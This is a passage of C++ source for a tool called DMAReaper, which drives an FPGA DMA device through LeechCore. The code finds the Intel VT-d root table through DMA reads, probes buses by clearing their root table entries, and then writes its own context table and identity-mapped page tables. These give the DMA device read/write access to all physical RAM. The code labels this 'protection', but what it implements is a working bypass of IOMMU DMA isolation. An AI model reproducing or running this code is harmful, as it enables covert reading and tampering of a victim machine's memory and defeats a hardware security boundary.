        // and won't notice we cleared the RTE
        LogVerbose("invalidating... ");
        InvalidateVtdCaches(mmioBase);

        Sleep(50);  // Additional settling time

        // Test if DMA still works
        LogVerbose("    >>> DMA test Bus %d... ", bus);
        bool canReadAfterClear = SafeDmaRead(m_hLC, TEST_ADDR, sizeof(testData), testData);

        if (!canReadAfterClear) {
            // DMA blocked - this is our device!
            LogVerbose("BLOCKED!\n\n");

            uint16_t deviceId = (uint16_t)(bus << 8);
            LogVerbose("============================================================\n");
            LogVerbose("[+] DMA Device Found!\n");
            LogVerbose("    Bus: %d, Dev: 0, Func: 0\n", bus);
            LogVerbose("    DeviceID: 0x%04X\n", deviceId);
            LogVerbose("[!] DMA is now blocked. RTE will be restored on reboot.\n");
            LogVerbose("============================================================\n");

            if (result) {
                result->found = true;
                result->deviceId = deviceId;
                result->bus = (uint8_t)bus;
                result->device = 0;
                result->function = 0;
            }
            LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, prevRetry);
            return true;
        }

        // DMA still works - restore original RTE
        WriteRootTableEntry(rootTableBase, (uint8_t)bus, originalRte);

        // Invalidate to restore cached entries to original state
        InvalidateVtdCaches(mmioBase);
        Sleep(30);

        // Verify restore
        INTEL_ROOT_TABLE_ENTRY restoredRte;
        bool restoreOk = ReadRootTableEntry(rootTableBase, (uint8_t)bus, restoredRte) &&
                         (restoredRte.lo == originalRte.lo);
        bool canReadAfterRestore = ReadBytes(TEST_ADDR, sizeof(testData), testData);

        if (!restoreOk || !canReadAfterRestore) {
            LogVerbose("no (restore issue: rte=%d, dma=%d)\n", restoreOk, canReadAfterRestore);
        } else {
            LogVerbose("no\n");
        }
    }

    LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, prevRetry);
    LogVerbose("\n[-] DMA device not found after scanning all buses\n");
    return false;

    } catch (const std::exception& e) {
        LogVerbose("\n[!] FATAL: Unhandled exception in AutoDetect: %s\n", e.what());
        LogVerbose("[!] This likely means IOMMU MMIO registers are not accessible via DMA.\n");
        LogUI("[-] Error: IOMMU registers not accessible\n");
        return false;
    }
}

//-----------------------------------------------------------------------------
// Page Table Memory Location
//-----------------------------------------------------------------------------

uint64_t DMAReaper::FindUnusedPhysicalMemory() {
    LogVerbose("[*] Searching for unused physical memory region...\n");

    const uint64_t REGION_SIZE = 0x200000;   // 2MB needed

    uint64_t ramSizeBytes = m_config.ramSizeGB * (1ULL << 30);
    if (ramSizeBytes < (4ULL << 30)) {
        ramSizeBytes = 16ULL << 30;
    }

    // Strategy 1: Search high memory (4GB to RAM_SIZE - 1GB)
    uint64_t highStart = 4ULL << 30;
    uint64_t highEnd = ramSizeBytes - (1ULL << 30);

    LogVerbose("[*] Searching high memory (0x%llX - 0x%llX)...\n", highStart, highEnd);

    for (uint64_t addr = highStart; addr < highEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            LogVerbose("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Strategy 2: Try near top of RAM
    uint64_t topStart = ramSizeBytes - (512ULL << 20);
    uint64_t topEnd = ramSizeBytes - (256ULL << 20);

    LogVerbose("[*] Searching near top of RAM (0x%llX - 0x%llX)...\n", topStart, topEnd);

    for (uint64_t addr = topStart; addr < topEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            LogVerbose("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Fallback: Use 75% of RAM
    uint64_t fallbackAddr = (ramSizeBytes * 3) / 4;
    fallbackAddr &= ~(REGION_SIZE - 1);

    LogVerbose("[!] No clearly unused region found, using fallback: 0x%016llX\n", fallbackAddr);
    return fallbackAddr;
}

//=============================================================================
// Intel VT-d Implementation
//=============================================================================

//-----------------------------------------------------------------------------
// Root / Context Table Entry Operations
//-----------------------------------------------------------------------------

bool DMAReaper::ReadRootTableEntry(uint64_t rootTableBase, uint8_t bus, INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return ReadBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (uint8_t*)&rte);
}

bool DMAReaper::WriteRootTableEntry(uint64_t rootTableBase, uint8_t bus, const INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return WriteBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (const uint8_t*)&rte);
}

bool DMAReaper::ReadContextTableEntry(uint64_t contextTableBase, uint8_t devfn, INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return ReadBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (uint8_t*)&cte);
}

bool DMAReaper::WriteContextTableEntry(uint64_t contextTableBase, uint8_t devfn, const INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return WriteBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (const uint8_t*)&cte);
}

//-----------------------------------------------------------------------------
// Identity-Mapped Page Tables
//-----------------------------------------------------------------------------

uint64_t DMAReaper::BuildIdentityPageTables(uint64_t baseAddr) {
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) numGbToMap = 64;
    if (numGbToMap > 512) numGbToMap = 512;

    LogVerbose("[*] Building Intel identity-mapped page tables at 0x%016llX\n", baseAddr);
    LogVerbose("    Target RAM size: %d GB\n", numGbToMap);

    const uint64_t PAGE_SIZE_LOCAL = 0x1000;
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB

    // Intel VT-d PTE: R=bit0, W=bit1, SuperPage=bit7
    const uint64_t PERM_BITS = 0x3;  // R + W
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_LOCAL;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_LOCAL);

    // Build PML4
    LogVerbose("[*] Writing PML4 table...\n");
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;
    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        LogVerbose("[-] Failed to write PML4\n");
        return 0;
    }

    // Build PDPT
    LogVerbose("[*] Writing PDPT table (%d entries)...\n", numGbToMap);
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < numGbToMap; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE_LOCAL)) | PERM_BITS;
    }
    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        LogVerbose("[-] Failed to write PDPT\n");
        return 0;
    }

    // Build PD tables with 2MB large pages
    LogVerbose("[*] Writing %d PD tables...\n", numGbToMap);
    for (int pdIndex = 0; pdIndex < numGbToMap; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;
        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }
        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_LOCAL), 0x1000, pd)) {
            LogVerbose("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }
    }

    LogVerbose("[+] Intel page tables built: %d GB identity mapping\n", numGbToMap);
    return pml4Addr;
}

//-----------------------------------------------------------------------------
// Preemptive Protection (Intel VT-d)
//-----------------------------------------------------------------------------

bool DMAReaper::PreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    LogUI("[*] Applying protection...\n");
    LogVerbose("\n============================================================\n");
    LogVerbose("  Intel VT-d Preemptive Protection\n");
    LogVerbose("============================================================\n");
    LogVerbose("  MMIO Base: 0x%016llX\n", mmioBase);
    LogVerbose("  Device ID: 0x%04X\n", deviceId);
    LogVerbose("============================================================\n\n");

    uint8_t bus = (deviceId >> 8) & 0xFF;
    uint8_t dev = (deviceId >> 3) & 0x1F;
    uint8_t func = deviceId & 0x07;
    uint8_t devfn = (dev << 3) | func;

    LogVerbose("[*] Target: Bus %02X, Dev %02X, Func %X (devfn=0x%02X)\n\n", bus, dev, func, devfn);

    try {

    // Step 1: Read IOMMU capabilities (needed for invalidation and SAGAW check)
    LogVerbose("[*] Step 1: Reading IOMMU capabilities...\n");
    if (!m_capsRead) {
        if (!ReadIommuCapabilities(mmioBase)) {
            LogVerbose("[!] Failed to read IOMMU capabilities - will attempt raw invalidation later\n");
        }
    } else {
        LogVerbose("[+] IOMMU capabilities already cached (TE=%s, QI=%s, RWBF=%s)\n",
                   m_translationEnabled ? "on" : "off",
                   m_qiEnabled ? "on" : "off",
                   m_rwbfRequired ? "yes" : "no");
    }

    if (m_capsRead && !m_translationEnabled) {
        LogVerbose("[!] VT-d translation is DISABLED (GSTS.TES=0)\n");
        LogVerbose("[!] Page table modifications may have no effect.\n");
        LogUI("[!] Warning: IOMMU translation not active\n");
        // Continue anyway - the RTE write may still be useful if TE is enabled later
    }

    if (m_capsRead) {
        LogVerbose("[*] Invalidation method: %s\n\n",
                   m_qiEnabled ? "Queued Invalidation (QI)" : "Register-based (CCMD+IOTLB)");
    }

    // Step 2: Get Root Table Base
    LogVerbose("[*] Step 2: Locating Root Table Base...\n");
    uint64_t rootTableBase = GetRootTableBase(mmioBase);
    if (rootTableBase == 0) {
        LogVerbose("[!] MMIO read failed, falling back to RAM scanner...\n");
        rootTableBase = ScanForRootTable();
        if (rootTableBase == 0) {
            LogUI("[-] Failed to locate root table\n");
            LogVerbose("[-] Root Table not found via MMIO or RAM scan\n");
            return false;
        }
    }
    LogVerbose("[+] Root Table Base: 0x%016llX\n\n", rootTableBase);

    // Step 3: Read current Root Table Entry
    LogVerbose("[*] Step 3: Reading Root Table Entry for bus %02X...\n", bus);
    INTEL_ROOT_TABLE_ENTRY currentRte;
    if (!ReadRootTableEntry(rootTableBase, bus, currentRte)) {
        LogVerbose("[-] Failed to read Root Table Entry for bus %02X\n", bus);
        return false;
    }

    bool rtePresent = currentRte.IsPresent();
    uint64_t contextTableBase = currentRte.GetContextTablePtr();

    LogVerbose("[+] Current RTE: lo=0x%016llX, hi=0x%016llX\n", currentRte.lo, currentRte.hi);
    LogVerbose("    Present=%s, ContextTable=0x%016llX\n\n",
          rtePresent ? "YES" : "NO", contextTableBase);

    // If RTE is present, read and log current CTE for this device
    if (rtePresent && contextTableBase != 0) {
        INTEL_CONTEXT_TABLE_ENTRY currentCte;
        if (ReadContextTableEntry(contextTableBase, devfn, currentCte)) {
            LogVerbose("    Current CTE[%02X]: lo=0x%016llX, hi=0x%016llX\n",
                       devfn, currentCte.lo, currentCte.hi);
            LogVerbose("    Present=%s, Type=%d, PageTable=0x%016llX, AGAW=%d, DomainID=%u\n\n",
                       currentCte.IsPresent() ? "YES" : "NO",
                       currentCte.GetTranslationType(),
                       currentCte.GetPageTablePtr(),
                       currentCte.GetAddressWidth(),
                       currentCte.GetDomainId());
        }
    }

    // Step 4: Find memory for our structures
    LogVerbose("[*] Step 4: Finding memory for page tables and context table...\n");
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        LogVerbose("[-] Failed to find unused physical memory region\n");
        return false;
    }

    uint64_t pageTableBase = tableMemory;
    uint64_t newContextTableBase = tableMemory + 0x50000;
    LogVerbose("[+] Page table region: 0x%016llX\n", pageTableBase);
    LogVerbose("[+] Context table at:  0x%016llX\n\n", newContextTableBase);

    // Step 5: Validate SAGAW before building page tables
    LogVerbose("[*] Step 5: Validating SAGAW...\n");
    if (m_capsRead) {
        uint32_t sagaw = INTEL_VTD_CAP::SAGAW(m_capReg);
        // We use AGAW=2 in CTE which corresponds to 48-bit (4-level page table)
        // SAGAW bit 2 (value 0x04) = 48-bit supported
        if (!(sagaw & 0x04)) {
            LogVerbose("[!] WARNING: SAGAW=0x%X does not support 48-bit addressing!\n", sagaw);
            LogVerbose("[!] Supported widths:");
            if (sagaw & 0x02) LogVerbose(" 39-bit");
            if (sagaw & 0x01) LogVerbose(" 30-bit");
            if (sagaw & 0x08) LogVerbose(" 57-bit");
            LogVerbose("\n");
            LogUI("[!] Warning: 48-bit page tables may not be supported\n");
            // Continue anyway - some implementations may still work
        } else {
            LogVerbose("[+] SAGAW=0x%X - 48-bit addressing supported\n\n", sagaw);
        }
    } else {
        LogVerbose("[!] Capabilities not available, assuming 48-bit SAGAW\n\n");
    }

    // Step 6: Build identity-mapped page tables
    LogUI("[*] Building page tables...\n");
    LogVerbose("[*] Step 6: Building identity-mapped page tables...\n");
    uint64_t pageTableRoot = BuildIdentityPageTables(pageTableBase);
    if (pageTableRoot == 0) {
        LogUI("[-] Failed to build page tables\n");
        LogVerbose("[-] Failed to build identity-mapped page tables\n");
        return false;
    }
    LogVerbose("[+] Page table root (PML4): 0x%016llX\n\n", pageTableRoot);

    // Step 7: Create Context Table
    LogUI("[*] Configuring device...\n");
    LogVerbose("[*] Step 7: Creating Context Table Entry for devfn=0x%02X...\n", devfn);

    uint8_t contextTable[0x1000] = {0};
    INTEL_CONTEXT_TABLE_ENTRY* ctePtr = (INTEL_CONTEXT_TABLE_ENTRY*)contextTable + devfn;

    ctePtr->lo = 0x1 |                                    // Present
                 (1ULL << 2) |                            // Translation Type = 1
                 (pageTableRoot & 0x000FFFFFFFFFF000ULL); // Page Table Pointer
    ctePtr->hi = 0x2 |                                    // AGAW = 2 (48-bit)
                 (1ULL << 8);                             // Domain ID = 1

    LogVerbose("    CTE.lo = 0x%016llX (Present, TT=1, PTP=0x%016llX)\n",
               ctePtr->lo, pageTableRoot);
    LogVerbose("    CTE.hi = 0x%016llX (AGAW=2/48-bit, DomainID=1)\n", ctePtr->hi);

    if (!WriteBytes(newContextTableBase, 0x1000, contextTable)) {
        LogVerbose("[-] Failed to write Context Table at 0x%016llX\n", newContextTableBase);
        return false;
    }
    LogVerbose("[+] Context Table written at: 0x%016llX\n\n", newContextTableBase);

    // Step 8: Update Root Table Entry
    LogVerbose("[*] Step 8: Writing new Root Table Entry...\n");
    INTEL_ROOT_TABLE_ENTRY newRte;
    newRte.lo = 0x1 | (newContextTableBase & 0x000FFFFFFFFFF000ULL);
    newRte.hi = 0;

    LogVerbose("    RTE.lo = 0x%016llX (Present, CTP=0x%016llX)\n",
               newRte.lo, newContextTableBase);

    if (!WriteRootTableEntry(rootTableBase, bus, newRte)) {
        LogUI("[-] Failed to configure device\n");
        LogVerbose("[-] Failed to write Root Table Entry for bus %02X\n", bus);
        return false;
    }

    // Reinforce write
    LogVerbose("    Reinforcing RTE write (10 iterations)...\n");
    for (int i = 0; i < 10; i++) {
        WriteRootTableEntry(rootTableBase, bus, newRte);
        Sleep(5);
    }
    LogVerbose("[+] Root Table Entry written and reinforced\n\n");

    // Step 9: Invalidate VT-d caches
    // Critical: Without this, the IOMMU continues using cached old RTE/CTE entries
    // and won't pick up our new page tables until next context-cache + IOTLB invalidation
    LogUI("[*] Invalidating IOMMU caches...\n");
    LogVerbose("[*] Step 9: Invalidating VT-d caches (context-cache + IOTLB)...\n");
    LogVerbose("    This forces the IOMMU to re-read the Root/Context table entries\n");
    LogVerbose("    and re-translate using our new identity-mapped page tables.\n");

    bool invalidateOk = InvalidateVtdCaches(mmioBase);
    if (!invalidateOk) {
        LogVerbose("[!] Cache invalidation may have failed - IOMMU might not see new entries\n");
        LogUI("[!] Warning: Cache invalidation uncertain\n");
    } else {
        LogVerbose("[+] VT-d caches invalidated successfully\n\n");
    }

    // Brief settling time after invalidation
    Sleep(50);

    // Step 10: Verify
    LogVerbose("[*] Step 10: Verifying Root Table Entry...\n");
    INTEL_ROOT_TABLE_ENTRY verifyRte;
    bool verified = false;
    if (ReadRootTableEntry(rootTableBase, bus, verifyRte)) {
        LogVerbose("    Read-back RTE: lo=0x%016llX, hi=0x%016llX\n", verifyRte.lo, verifyRte.hi);
        if (verifyRte.IsPresent() && verifyRte.GetContextTablePtr() == newContextTableBase) {
            LogVerbose("[+] Root Table Entry verification PASSED\n");
            verified = true;

            // Also verify CTE
            INTEL_CONTEXT_TABLE_ENTRY verifyCte;
            if (ReadContextTableEntry(newContextTableBase, devfn, verifyCte)) {
                LogVerbose("    Read-back CTE: lo=0x%016llX, hi=0x%016llX\n",
                           verifyCte.lo, verifyCte.hi);
                if (verifyCte.IsPresent() && verifyCte.GetPageTablePtr() == pageTableRoot) {
                    LogVerbose("[+] Context Table Entry verification PASSED\n");
                } else {
                    LogVerbose("[!] WARNING: Context Table Entry mismatch\n");
                    LogVerbose("    Expected: Present=1, PTP=0x%016llX\n", pageTableRoot);
                    LogVerbose("    Got:      Present=%d, PTP=0x%016llX\n",
                               verifyCte.IsPresent(), verifyCte.GetPageTablePtr());
                }
            }
        } else {
            LogVerbose("[!] WARNING: Root Table Entry values unexpected\n");
            LogVerbose("    Expected: Present=1, CTP=0x%016llX\n", newContextTableBase);
            LogVerbose("    Got:      Present=%d, CTP=0x%016llX\n",
                       verifyRte.IsPresent(), verifyRte.GetContextTablePtr());
        }
    } else {
        LogVerbose("[-] Failed to read back Root Table Entry for verification\n");
    }

    LogVerbose("\n============================================================\n");
    LogVerbose("  Intel VT-d Preemptive Protection Complete\n");
    LogVerbose("============================================================\n");
    LogVerbose("  RTE Verified:      %s\n", verified ? "YES" : "NO");
    LogVerbose("  Cache Invalidated: %s\n", invalidateOk ? "YES" : "UNCERTAIN");
    LogVerbose("  Translation:       %s\n", m_translationEnabled ? "ACTIVE" : "INACTIVE");
    LogVerbose("============================================================\n\n");

    if (verified) {
        LogUI("[+] Protection applied successfully\n");
    } else {
        LogUI("[-] Protection applied but verification failed\n");
    }

    return verified;

    } catch (const std::exception& e) {
        LogVerbose("\n[!] FATAL: Unhandled exception in PreemptiveProtect: %s\n", e.what());
        LogVerbose("[!] This likely means IOMMU MMIO registers are not accessible via DMA.\n");
        LogUI("[-] Error: IOMMU registers not accessible\n");
        return false;
    }
}

//-----------------------------------------------------------------------------
// Diagnostic Scan
//-----------------------------------------------------------------------------

bool DMAReaper::AnalyzePageTableRanges(uint64_t pageTableRoot, int level) {
    if (pageTableRoot == 0) {
        LogVerbose("  No page table - pass-through mode\n");
        return true;
    }

    uint8_t pml4Data[0x1000];
    if (!ReadBytes(pageTableRoot, 0x1000, pml4Data)) {
        LogVerbose("  [-] Failed to read PML4\n");
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4Data;
    if (!(pml4Entries[0] & 0x1)) {
        LogVerbose("  BLOCKED: All memory (PML4[0] not present)\n");
        return true;
    }

    uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;
    uint8_t pdptData[0x1000];
    if (!ReadBytes(pdptAddr, 0x1000, pdptData)) {
        LogVerbose("  [-] Failed to read PDPT\n");
        return false;
    }

    uint64_t ramGigabytes = m_config.ramSizeGB;
    if (ramGigabytes == 0 || ramGigabytes > 512) ramGigabytes = 64;

    uint64_t allowedGB = 0, blockedGB = 0;
    uint64_t* pdptEntries = (uint64_t*)pdptData;
    for (uint64_t gb = 0; gb < ramGigabytes; gb++) {
        if (pdptEntries[gb] & 0x1) {
            allowedGB++;
        } else {
            blockedGB++;
        }
    }

    LogVerbose("  ALLOWED: %llu GB, BLOCKED: %llu GB\n", allowedGB, blockedGB);
    return true;
}

bool DMAReaper::ScanRootTable(uint64_t rootTableBase) {
    LogVerbose("Scanning for PROTECTED devices (Intel VT-d, Bus 0-10)...\n\n");

    int protectedDevices = 0;
    std::set<uint64_t> seenPageTableRoots;

    struct ProtectedDevice {
        uint8_t bus, dev, func;
        int translationType;
        uint64_t pageTableRoot;
    };
    std::vector<ProtectedDevice> protectedList;

    for (uint8_t bus = 0; bus <= 10; bus++) {
        INTEL_ROOT_TABLE_ENTRY rte;
        if (!ReadRootTableEntry(rootTableBase, bus, rte)) {
            continue;
        }

        if (!rte.IsPresent()) continue;

        uint64_t ctxBase = rte.GetContextTablePtr();
        if (ctxBase == 0) continue;

        for (uint16_t devfn = 0; devfn < 256; devfn++) {
            INTEL_CONTEXT_TABLE_ENTRY cte;
            if (!ReadContextTableEntry(ctxBase, (uint8_t)devfn, cte)) {
                continue;
            }

            if (!cte.IsPresent()) continue;

            int translationType = cte.GetTranslationType();
            uint64_t pageTableRoot = cte.GetPageTablePtr();

            if (translationType == 1 && pageTableRoot != 0) {
                ProtectedDevice pd;
                pd.bus = bus;
                pd.dev = (devfn >> 3) & 0x1F;
                pd.func = devfn & 0x07;
                pd.translationType = translationType;
                pd.pageTableRoot = pageTableRoot;

                protectedList.push_back(pd);
                protectedDevices++;
            }
        }
    }

    if (protectedDevices == 0) {
        LogVerbose("[+] No protected devices found - all devices have passthrough access!\n");
        return true;
    }

    LogVerbose("============================================================\n");
    LogVerbose("  Found %d PROTECTED devices:\n", protectedDevices);
    LogVerbose("============================================================\n\n");

    for (const auto& pd : protectedList) {
        LogVerbose("%02X:%02X.%X     Type=%d     0x%016llX\n",
              pd.bus, pd.dev, pd.func, pd.translationType, pd.pageTableRoot);
    }

    for (const auto& pd : protectedList) {
        if (seenPageTableRoots.find(pd.pageTableRoot) != seenPageTableRoots.end()) {
            continue;
        }
        seenPageTableRoots.insert(pd.pageTableRoot);

        LogVerbose("\n  Page Table 0x%016llX\n", pd.pageTableRoot);
        AnalyzePageTableRanges(pd.pageTableRoot, 4);
    }

    return true;
}

bool DMAReaper::DiagnosticScan(uint64_t mmioBase, uint16_t targetDeviceId) {
    LogVerbose("============================================================\n");
    LogVerbose("  Intel DIAGNOSTIC MODE - Read Only Scan\n");
    LogVerbose("============================================================\n\n");

    try {
        uint64_t rootTableBase = GetRootTableBase(mmioBase);
        if (rootTableBase == 0) {
            LogVerbose("[!] MMIO read failed, falling back to RAM scanner...\n");
            rootTableBase = ScanForRootTable();
            if (rootTableBase == 0) {
                LogVerbose("[-] Root Table not found via MMIO or RAM scan\n");
                return false;
            }
        }
        LogVerbose("    Root Table Base: 0x%016llX\n", rootTableBase);

        uint8_t bus = (targetDeviceId >> 8) & 0xFF;
        uint8_t dev = (targetDeviceId >> 3) & 0x1F;
        uint8_t func = targetDeviceId & 0x07;
        uint8_t devfn = (dev << 3) | func;

        LogVerbose("    Target: Bus %02X, Dev %02X, Func %X\n", bus, dev, func);

        INTEL_ROOT_TABLE_ENTRY rte;
        if (ReadRootTableEntry(rootTableBase, bus, rte)) {
            LogVerbose("    RTE Present: %s, ContextTable: 0x%016llX\n",
                      rte.IsPresent() ? "YES" : "NO", rte.GetContextTablePtr());

            if (rte.IsPresent()) {
                uint64_t ctxBase = rte.GetContextTablePtr();
                INTEL_CONTEXT_TABLE_ENTRY cte;
                if (ReadContextTableEntry(ctxBase, devfn, cte)) {
                    LogVerbose("    CTE Present: %s, Type: %d, PageTable: 0x%016llX\n",
                              cte.IsPresent() ? "YES" : "NO",
                              cte.GetTranslationType(),
                              cte.GetPageTablePtr());

                    if (cte.IsPresent() && cte.GetTranslationType() == 1) {
                        AnalyzePageTableRanges(cte.GetPageTablePtr(), 4);
                    }
                }
            }
        }

        // Also scan Root Table for all protected devices
        LogVerbose("\n");
        ScanRootTable(rootTableBase);

        return true;
    } catch (const std::exception& e) {
        LogVerbose("[-] Error during diagnostic scan: %s\n", e.what());
        return false;
    }
}
